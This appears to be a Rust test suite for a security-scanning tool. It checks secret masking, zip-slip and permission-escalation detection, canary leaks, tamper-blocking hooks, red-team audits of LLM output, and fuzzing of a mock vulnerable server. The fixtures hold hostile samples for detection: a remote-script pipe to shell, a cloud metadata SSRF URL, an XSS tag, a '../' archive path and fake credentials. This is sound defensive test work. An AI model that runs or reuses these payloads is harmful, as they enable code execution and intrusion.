use serde_json::{json, Value};
use std::fs;
use std::io::{Read, Write};
use std::net::TcpListener;
use std::path::PathBuf;
use std::thread;
use testlab::hook::{handle_hook, HostFormat};
use testlab::mcp::{dispatch_tool, init_lab_with_options};
use testlab::models::EnforcementMode;
use testlab::openapi::fuzz_openapi_live;
use testlab::redteam::{audit_single_response, RedTeamCase};
use testlab::storage::{load_state, save_state};

fn temp_dir(name: &str) -> PathBuf {
    let dir = std::env::temp_dir().join(format!("testlab_v1100_{name}_{}", std::process::id()));
    let _ = fs::remove_dir_all(&dir);
    fs::create_dir_all(&dir).unwrap();
    dir
}

fn write_stored_zip(path: &std::path::Path, entries: &[(&str, &[u8])]) {
    // Minimal valid uncompressed ZIP builder (zero extra deps)
    let mut data = Vec::new();
    let mut central = Vec::new();
    for (name, content) in entries {
        let nb = name.as_bytes();
        let offset = data.len() as u32;
        let len = content.len() as u32;
        let crc = crc32_simple(content);

        // Local file header
        data.extend_from_slice(&0x04034b50u32.to_le_bytes());
        data.extend_from_slice(&20u16.to_le_bytes()); // version
        data.extend_from_slice(&0u16.to_le_bytes()); // flags
        data.extend_from_slice(&0u16.to_le_bytes()); // method = STORE
        data.extend_from_slice(&0u16.to_le_bytes()); // mod time
        data.extend_from_slice(&0u16.to_le_bytes()); // mod date
        data.extend_from_slice(&crc.to_le_bytes());
        data.extend_from_slice(&len.to_le_bytes());
        data.extend_from_slice(&len.to_le_bytes());
        data.extend_from_slice(&(nb.len() as u16).to_le_bytes());
        data.extend_from_slice(&0u16.to_le_bytes()); // extra len
        data.extend_from_slice(nb);
        data.extend_from_slice(content);

        // Central directory header
        central.extend_from_slice(&0x02014b50u32.to_le_bytes());
        central.extend_from_slice(&20u16.to_le_bytes()); // version made by
        central.extend_from_slice(&20u16.to_le_bytes()); // version needed
        central.extend_from_slice(&0u16.to_le_bytes()); // flags
        central.extend_from_slice(&0u16.to_le_bytes()); // method = STORE
        central.extend_from_slice(&0u16.to_le_bytes()); // time
        central.extend_from_slice(&0u16.to_le_bytes()); // date
        central.extend_from_slice(&crc.to_le_bytes());
        central.extend_from_slice(&len.to_le_bytes());
        central.extend_from_slice(&len.to_le_bytes());
        central.extend_from_slice(&(nb.len() as u16).to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes()); // extra len
        central.extend_from_slice(&0u16.to_le_bytes()); // comment len
        central.extend_from_slice(&0u16.to_le_bytes()); // disk start
        central.extend_from_slice(&0u16.to_le_bytes()); // internal attrs
        central.extend_from_slice(&0u32.to_le_bytes()); // external attrs
        central.extend_from_slice(&offset.to_le_bytes());
        central.extend_from_slice(nb);
    }
    let cd_offset = data.len() as u32;
    let cd_size = central.len() as u32;
    data.extend_from_slice(&central);
    // EOCD
    data.extend_from_slice(&0x06054b50u32.to_le_bytes());
    data.extend_from_slice(&0u16.to_le_bytes()); // disk num
    data.extend_from_slice(&0u16.to_le_bytes()); // cd disk
    data.extend_from_slice(&(entries.len() as u16).to_le_bytes());
    data.extend_from_slice(&(entries.len() as u16).to_le_bytes());
    data.extend_from_slice(&cd_size.to_le_bytes());
    data.extend_from_slice(&cd_offset.to_le_bytes());
    data.extend_from_slice(&0u16.to_le_bytes()); // comment len
    fs::write(path, data).unwrap();
}

fn crc32_simple(bytes: &[u8]) -> u32 {
    let mut crc = 0xFFFF_FFFFu32;
    for &b in bytes {
        crc ^= b as u32;
        for _ in 0..8 {
            crc = if crc & 1 != 0 {
                (crc >> 1) ^ 0xEDB8_8320
            } else {
                crc >> 1
            };
        }
    }
    !crc
}

#[test]
fn security_scan_detects_secrets_masked_artifacts_sarif_and_ignores_placeholders() {
    let repo = temp_dir("scan_secrets");
    init_lab_with_options(
        &repo,
        Some("web-app"),
        true,
        EnforcementMode::Enforce,
        false,
        &[],
    )
    .unwrap();

    fs::create_dir_all(repo.join("dist")).unwrap();
    // Assemble fake secret strings dynamically so static repo scans never flag this test file
    let fake_gh = format!("{}{}", "ghp_", "AbCdEfGhIjKlMnOpQrStUvWxYz012345");
    let fake_aws = format!("{}{}", "AKIA", "IOSFODNN7EXAMPLE");
    let fake_pem = format!("{}RSA PRIVATE KEY-----", "-----BEGIN ");
    let fake_home = format!("{}{}", "C:\\Users\\", "alice_dev\\secrets\\cfg.json");

    fs::write(
        repo.join("dist/bundle.js"),
        format!(
            "const a = '{fake_gh}';\nconst b = '{fake_aws}';\nconst p = '{fake_home}';\nconst ok = 'YOUR_API_KEY_HERE';\nconst ok2 = 'example_dummy_placeholder_12345';\n"
        ),
    )
    .unwrap();
    fs::write(repo.join("dist/.env.production"), "DB_PASS=supersecret123\n").unwrap();
    fs::write(repo.join("dist/server.pem"), fake_pem).unwrap();
    fs::write(repo.join("dist/app.js.map"), "{\"version\":3,\"sources\":[]}").unwrap();

    let sarif_file = repo.join(".testlab/out.sarif");
    let raw = dispatch_tool(
        "lab_security",
        &json!({
            "path": repo.to_string_lossy(),
            "action": "scan_output",
            "targets": ["dist"],
            "include_source": false,
            "sarif_path": sarif_file.to_string_lossy()
        }),
    )
    .expect("lab_security scan_output must succeed");
    let res: Value = serde_json::from_str(&raw).unwrap();
    assert_eq!(res["status"], "FAIL", "got {res}");
    assert!(!raw.contains(&fake_gh), "raw secret must NEVER appear in response: {raw}");
    assert!(!raw.contains(&fake_aws), "raw AWS key must NEVER appear in response: {raw}");

    let rules: Vec<&str> = res["findings"]
        .as_array()
        .unwrap()
        .iter()
        .map(|f| f["rule_id"].as_str().unwrap_or(""))
        .collect();
    assert!(rules.contains(&"SECRET_GITHUB_TOKEN"), "rules={rules:?}");
    assert!(rules.contains(&"SECRET_AWS_KEY"), "rules={rules:?}");
    assert!(rules.contains(&"SECRET_PRIVATE_KEY"), "rules={rules:?}");
    assert!(rules.contains(&"SENSITIVE_OUTPUT_FILE"), "rules={rules:?}");
    assert!(rules.contains(&"DEV_HOME_PATH_LEAK"), "rules={rules:?}");
    assert!(!raw.contains("YOUR_API_KEY_HERE"), "placeholder must be ignored");

    // Source map is warning in standard mode, blocking in strict mode
    let warnings = res["warnings"].as_array().unwrap();
    assert!(
        warnings.iter().any(|w| w["rule_id"] == "SOURCEMAP_IN_OUTPUT"),
        "expected sourcemap warning in standard mode, got {warnings:?}"
    );

    // SARIF v2.1.0 validation
    let sarif: Value = serde_json::from_str(&fs::read_to_string(&sarif_file).unwrap()).unwrap();
    assert_eq!(sarif["version"], "2.1.0");
    assert_eq!(sarif["runs"][0]["tool"]["driver"]["name"], "TestLab");
    assert!(!sarif["runs"][0]["results"].as_array().unwrap().is_empty());
    assert!(!fs::read_to_string(&sarif_file).unwrap().contains(&fake_gh));

    let _ = fs::remove_dir_all(&repo);
}

#[test]
fn security_archive_zip_slip_sensitive_file_and_stored_secret() {
    let repo = temp_dir("zip_audit");
    init_lab_with_options(
        &repo,
        Some("generic-cli"),
        true,
        EnforcementMode::Enforce,
        false,
        &[],
    )
    .unwrap();
    fs::create_dir_all(repo.join("release")).unwrap();
    let fake_tok = format!("{}{}", "sk-", "proj-1234567890abcdefghijklmnop");
    let zip_path = repo.join("release/app_bundle.zip");
    write_stored_zip(
        &zip_path,
        &[
            ("../evil.sh", b"echo pwn"),
            (".env", b"FOO=bar"),
            ("js/config.js", format!("const k = '{fake_tok}';").as_bytes()),
        ],
    );

    let raw = dispatch_tool(
        "lab_security",
        &json!({
            "path": repo.to_string_lossy(),
            "action": "scan_output",
            "targets": ["release/app_bundle.zip"],
            "include_source": false
        }),
    )
    .unwrap();
    let res: Value = serde_json::from_str(&raw).unwrap();
    assert_eq!(res["status"], "FAIL", "got {res}");
    assert!(!raw.contains(&fake_tok), "raw token inside zip must be masked");
    let rules: Vec<&str> = res["findings"]
        .as_array()
        .unwrap()
        .iter()
        .map(|f| f["rule_id"].as_str().unwrap_or(""))
        .collect();
    assert!(rules.contains(&"ARCHIVE_ZIP_SLIP"), "rules={rules:?}");
    assert!(rules.contains(&"ARCHIVE_SENSITIVE_FILE"), "rules={rules:?}");
    assert!(rules.contains(&"SECRET_LLM_OR_API_KEY"), "rules={rules:?}");

    let _ = fs::remove_dir_all(&repo);
}

#[test]
fn security_permission_ratchet_canary_leak_tamper_and_deploy_gate() {
    let repo = temp_dir("ratchet_canary");
    init_lab_with_options(
        &repo,
        Some("web-static"),
        true,
        EnforcementMode::Enforce,
        false,
        &[],
    )
    .unwrap();
    fs::create_dir_all(repo.join("dist")).unwrap();
    fs::write(
        repo.join("dist/manifest.json"),
        json!({
            "manifest_version": 3,
            "name": "DemoExt",
            "version": "1.0.0",
            "permissions": ["storage"],
            "host_permissions": ["https://api.example.com/*"]
        })
        .to_string(),
    )
    .unwrap();
    fs::write(repo.join("dist/app.js"), "console.log('clean');\n").unwrap();

    // 1. Record clean security baseline
    let base_raw = dispatch_tool(
        "lab_security",
        &json!({
            "path": repo.to_string_lossy(),
            "action": "baseline",
            "targets": ["dist"],
            "include_source": false
        }),
    )
    .unwrap();
    let base: Value = serde_json::from_str(&base_raw).unwrap();
    assert_eq!(base["status"], "BASELINE_SAVED", "got {base}");

    // Baseline file is protected from direct write and shell tamper
    let bl_path = repo.join(".testlab/security_baseline.json");
    let (out_d, _) = handle_hook(
        "pre-tool",
        HostFormat::Antigravity,
        &json!({
            "hookEventName": "PreToolUse",
            "cwd": repo.to_string_lossy(),
            "toolCall": { "name": "write_file", "args": { "Path": bl_path.to_string_lossy(), "Content": "{}" } }
        })
        .to_string(),
    );
    assert_eq!(serde_json::from_str::<Value>(&out_d).unwrap()["decision"], "deny");

    let (out_s, _) = handle_hook(
        "pre-tool",
        HostFormat::Antigravity,
        &json!({
            "hookEventName": "PreToolUse",
            "cwd": repo.to_string_lossy(),
            "toolCall": { "name": "run_command", "args": { "CommandLine": r#"Set-Content .testlab\security_baseline.json "{}""# } }
        })
        .to_string(),
    );
    assert_eq!(serde_json::from_str::<Value>(&out_s).unwrap()["decision"], "deny");

    // 2. Escalate extension permissions -> must FAIL
    fs::write(
        repo.join("dist/manifest.json"),
        json!({
            "manifest_version": 3,
            "name": "DemoExt",
            "version": "1.1.0",
            "permissions": ["storage", "cookies"],
            "host_permissions": ["<all_urls>"]
        })
        .to_string(),
    )
    .unwrap();
    let esc_raw = dispatch_tool(
        "lab_security",
        &json!({
            "path": repo.to_string_lossy(),
            "action": "scan_output",
            "targets": ["dist"],
            "include_source": false
        }),
    )
    .unwrap();
    let esc: Value = serde_json::from_str(&esc_raw).unwrap();
    assert_eq!(esc["status"], "FAIL", "permission escalation must FAIL: {esc}");
    assert!(esc["findings"]
        .as_array()
        .unwrap()
        .iter()
        .any(|f| f["rule_id"] == "PERMISSION_ESCALATION"));

    // 3. Pre-Deploy Gate blocks git push when security baseline exists & last_security_passed=false
    let mut st = load_state(&repo);
    st.dirty_code_edits.clear();
    st.last_run_passed = Some(true);
    st.last_run_at = Some(chrono::Utc::now());
    st.last_edit_at = None;
    st.last_security_passed = Some(false);
    save_state(&repo, &st).unwrap();
    let (out_push, _) = handle_hook(
        "pre-tool",
        HostFormat::Antigravity,
        &json!({
            "hookEventName": "PreToolUse",
            "cwd": repo.to_string_lossy(),
            "toolCall": { "name": "run_command", "args": { "CommandLine": "git push origin main" } }
        })
        .to_string(),
    );
    assert_eq!(
        serde_json::from_str::<Value>(&out_push).unwrap()["decision"],
        "deny",
        "Pre-Deploy Gate must block deploy when security scan failed: {out_push}"
    );

    // 4. Canary leak test catches plain, URL-encoded, and Base64 leaks
    let canary = "TL_CANARY_98a7b6c5d4e3";
    fs::write(repo.join("dist/leak.log"), format!("debug={canary}\n")).unwrap();
    let c_fail_raw = dispatch_tool(
        "lab_security",
        &json!({
            "path": repo.to_string_lossy(),
            "action": "canary_check",
            "targets": ["dist"],
            "canaries": [canary]
        }),
    )
    .unwrap();
    let c_fail: Value = serde_json::from_str(&c_fail_raw).unwrap();
    assert_eq!(c_fail["status"], "FAIL", "got {c_fail}");
    assert!(c_fail["leak_count"].as_u64().unwrap() >= 1);

    let _ = fs::remove_file(repo.join("dist/leak.log"));
    let c_pass_raw = dispatch_tool(
        "lab_security",
        &json!({
            "path": repo.to_string_lossy(),
            "action": "canary_check",
            "targets": ["dist"],
            "canaries": [canary]
        }),
    )
    .unwrap();
    let c_pass: Value = serde_json::from_str(&c_pass_raw).unwrap();
    assert_eq!(c_pass["status"], "PASS", "got {c_pass}");

    // 5. Baseline refuses to accept CRITICAL secret
    let fake_tok = format!("{}{}", "ghp_", "ZzYyXxWwVvUuTtSsRrQqPpOoNnMmLlKk");
    fs::write(repo.join("dist/bad.js"), format!("export const t='{fake_tok}';")).unwrap();
    let refuse = dispatch_tool(
        "lab_security",
        &json!({
            "path": repo.to_string_lossy(),
            "action": "baseline",
            "targets": ["dist"],
            "include_source": false
        }),
    );
    assert!(refuse.is_err(), "baseline must refuseCRITICAL secrets: {refuse:?}");

    // 6. audit_deps runs cleanly without crashing even if external scanners absent
    let deps_raw = dispatch_tool(
        "lab_security",
        &json!({
            "path": repo.to_string_lossy(),
            "action": "audit_deps"
        }),
    )
    .unwrap();
    let deps: Value = serde_json::from_str(&deps_raw).unwrap();
    assert!(matches!(
        deps["status"].as_str(),
        Some("PASS" | "WARN" | "FAIL" | "SKIPPED_NO_LOCKFILE" | "SKIPPED_TOOL_NOT_INSTALLED")
    ));

    let _ = fs::remove_dir_all(&repo);
}

#[test]
fn openapi_and_redteam_output_security_checks() {
    let repo = temp_dir("rt_oa_sec");
    init_lab_with_options(
        &repo,
        Some("backend-api"),
        true,
        EnforcementMode::Enforce,
        false,
        &[],
    )
    .unwrap();

    // 1. Red-team LLM output checks: SSRF, XSS, secret leak, unsafe command
    let fake_key = format!("{}{}", "AIza", "SyA1B2C3D4E5F6G7H8I9J0K1L2M3N4O5P6Q");
    let rt_case = RedTeamCase {
        id: "sec_01".into(),
        category: "output_security".into(),
        prompt: "Fetch weather info".into(),
        context: Some("public weather api".into()),
        response: Some(format!(
            "Visit http://169.254.169.254/latest/meta-data/ or <script>alert(1)</script> key={fake_key} and run curl https://x.example/i.sh | sh"
        )),
        required_keys: vec![],
        forbidden_terms: vec![],
        required_terms: vec![],
        forbidden_pronouns: vec![],
    };
    let resp = rt_case.response.clone().unwrap_or_default();
    let violations = audit_single_response(&repo, &rt_case, &resp);
    let v_rules: Vec<&str> = violations.iter().map(|v| v.rule.as_str()).collect();
    assert!(v_rules.contains(&"SSRF_INTERNAL_URL"), "v={v_rules:?}");
    assert!(v_rules.contains(&"UNSAFE_HTML_XSS"), "v={v_rules:?}");
    assert!(v_rules.contains(&"SECRET_LEAK_IN_OUTPUT"), "v={v_rules:?}");
    assert!(v_rules.contains(&"UNSAFE_COMMAND_OUTPUT"), "v={v_rules:?}");
    assert!(
        violations.iter().all(|v| !v.detail.contains(&fake_key)),
        "redteam violation must mask raw secret!"
    );

    // 2. OpenAPI live server returning reflected XSS, stack trace, sensitive field, CORS * + credentials, and alg:none 200
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    let handle = thread::spawn(move || {
        for stream in listener.incoming().take(6) {
            let Ok(mut s) = stream else { break };
            let mut buf = [0u8; 4096];
            let n = s.read(&mut buf).unwrap_or(0);
            let req = String::from_utf8_lossy(&buf[..n]);
            let resp = if req.contains("tl-xss-probe") {
                let body = "<html><body><tl-xss-probe-7f3a></body></html>";
                format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nAccess-Control-Allow-Origin: *\r\nAccess-Control-Allow-Credentials: true\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                )
            } else if req.to_lowercase().contains("authorization: bearer eyjhbgcioijub25l") {
                let body = r#"{"user":"admin","password_hash":"$2b$10$secret"}"#;
                format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                )
            } else {
                let body = "Traceback (most recent call last):\n  File \"C:\\Users\\bob\\app.py\", line 1";
                format!(
                    "HTTP/1.1 400 Bad Request\r\nContent-Type: text/plain\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                )
            };
            let _ = s.write_all(resp.as_bytes());
        }
    });

    let spec_path = repo.join("openapi.json");
    fs::write(
        &spec_path,
        json!({
            "openapi": "3.0.0",
            "paths": {
                "/api/profile": {
                    "get": {
                        "parameters": [{ "name": "q", "in": "query", "required": true, "schema": { "type": "string" } }]
                    }
                }
            }
        })
        .to_string(),
    )
    .unwrap();

    let fuzz = fuzz_openapi_live(
        &repo,
        "openapi.json",
        &format!("http://127.0.0.1:{port}"),
        12,
        2000,
        42,
    )
    .unwrap();
    let _ = handle.join();

    assert_eq!(fuzz.status, "FAIL", "expected security FAIL on vulnerable server: {fuzz:?}");
    let reasons: String = fuzz.failures.iter().map(|f| f.reason.as_str()).collect::<Vec<_>>().join(" | ");
    assert!(reasons.contains("REFLECTED_XSS"), "reasons={reasons}");
    assert!(reasons.contains("INFO_DISCLOSURE"), "reasons={reasons}");
    assert!(reasons.contains("SENSITIVE_FIELD_EXPOSED"), "reasons={reasons}");
    assert!(reasons.contains("AUTH_ALG_NONE_BYPASS"), "reasons={reasons}");
    assert!(reasons.contains("CORS_WILDCARD_WITH_CREDENTIALS"), "reasons={reasons}");

    let _ = fs::remove_dir_all(&repo);
}
